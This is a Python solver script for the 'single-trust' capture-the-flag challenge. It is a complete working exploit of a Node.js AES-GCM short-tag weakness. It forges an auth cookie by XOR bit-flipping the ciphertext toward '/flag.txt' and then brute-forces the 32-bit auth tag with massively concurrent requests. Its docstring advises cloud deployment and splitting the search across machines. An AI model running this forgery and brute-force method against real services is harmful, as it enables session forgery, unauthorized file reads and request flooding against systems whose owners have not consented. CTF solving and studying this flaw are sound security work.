#!/usr/bin/env python3
"""
single-trust CTF Challenge Solution
====================================
AES-GCM Short Auth Tag Brute Force Attack

Vulnerability: Node.js GCM accepts 4-byte (32-bit) auth tags instead of 16-byte.
This reduces the brute force space from 2^128 to 2^32.

Attack:
1. Get valid cookie with known plaintext structure
2. XOR-flip ciphertext to decrypt to {"tmpfile":"/flag.txt"}
3. Brute force 4-byte auth tag

Deploy on cloud near CTF infrastructure for ~50k req/s = ~24 hour solve time.

Usage:
    python3 solve.py [start_tag] [end_tag]

For distributed: split the 2^32 space across multiple machines.
"""

import asyncio
import aiohttp
import base64
import struct
import sys
import time
from urllib.parse import quote

HOST = "https://single-trust.chall.lac.tf"
KNOWN_PREFIX = b'{"tmpfile":"/tmp/pastestore/'
TARGET = b'{"tmpfile":"/flag.txt"}'

async def get_cookie(session):
    async with session.get(f"{HOST}/") as resp:
        cookies = resp.headers.getall("Set-Cookie", [])
        for c in cookies:
            if c.startswith("auth="):
                from urllib.parse import unquote
                return unquote(c.split(";")[0].replace("auth=", ""))
    return None

async def test_cookie(session, cookie):
    headers = {"Cookie": f"auth={quote(cookie)}"}
    try:
        async with session.get(f"{HOST}/", headers=headers, timeout=aiohttp.ClientTimeout(total=5)) as resp:
            has_set_cookie = "Set-Cookie" in resp.headers
            data = await resp.text()
            return not has_set_cookie, data
    except:
        return None, None

async def main():
    start_tag = int(sys.argv[1]) if len(sys.argv) > 1 else 0
    end_tag = int(sys.argv[2]) if len(sys.argv) > 2 else 0x100000000

    print(f"=== single-trust Solver ===")
    print(f"Range: {start_tag} to {end_tag} ({end_tag - start_tag:,} tags)")
    print()

    connector = aiohttp.TCPConnector(limit=500, force_close=False)
    async with aiohttp.ClientSession(connector=connector) as session:
        # Get valid cookie
        print("[*] Getting valid cookie...")
        orig_cookie = await get_cookie(session)
        if not orig_cookie:
            print("[-] Failed to get cookie")
            return

        iv_b64, tag_b64, ct_b64 = orig_cookie.split(".")
        iv = base64.b64decode(iv_b64)
        ct = base64.b64decode(ct_b64)

        print(f"[+] Got cookie, CT length: {len(ct)}")

        # Create modified ciphertext
        new_ct = bytearray(len(TARGET))
        for i in range(len(TARGET)):
            new_ct[i] = ct[i] ^ KNOWN_PREFIX[i] ^ TARGET[i]

        new_iv_b64 = iv_b64
        new_ct_b64 = base64.b64encode(bytes(new_ct)).decode()

        print(f"[*] Modified CT: {new_ct.hex()}")
        print(f"[*] Starting brute force...")
        print()

        checked = 0
        start_time = time.time()
        BATCH_SIZE = 1000

        for batch_start in range(start_tag, end_tag, BATCH_SIZE):
            batch_end = min(batch_start + BATCH_SIZE, end_tag)
            tasks = []

            for tag_val in range(batch_start, batch_end):
                tag = struct.pack(">I", tag_val)
                tag_b64 = base64.b64encode(tag).decode()
                cookie = f"{new_iv_b64}.{tag_b64}.{new_ct_b64}"
                tasks.append(test_cookie(session, cookie))

            results = await asyncio.gather(*tasks)
            checked += len(results)

            for i, (success, data) in enumerate(results):
                if success:
                    tag_val = batch_start + i
                    tag = struct.pack(">I", tag_val)
                    print(f"\n\n[+] SUCCESS! Tag: {tag.hex()} ({tag_val})")

                    # Extract flag
                    import re
                    match = re.search(r'<textarea[^>]*>([^<]*)</textarea>', data)
                    if match:
                        print(f"[FLAG] {match.group(1)}")
                    return

            # Progress
            elapsed = time.time() - start_time
            rate = checked / elapsed if elapsed > 0 else 0
            remaining = (end_tag - start_tag - checked) / rate if rate > 0 else float('inf')
            pct = checked / (end_tag - start_tag) * 100
            print(f"\r[*] {checked:,} ({pct:.4f}%) | {rate:.0f}/s | ETA: {remaining/3600:.1f}h", end="", flush=True)

        print(f"\n[-] Tag not found in range {start_tag}-{end_tag}")

if __name__ == "__main__":
    asyncio.run(main())
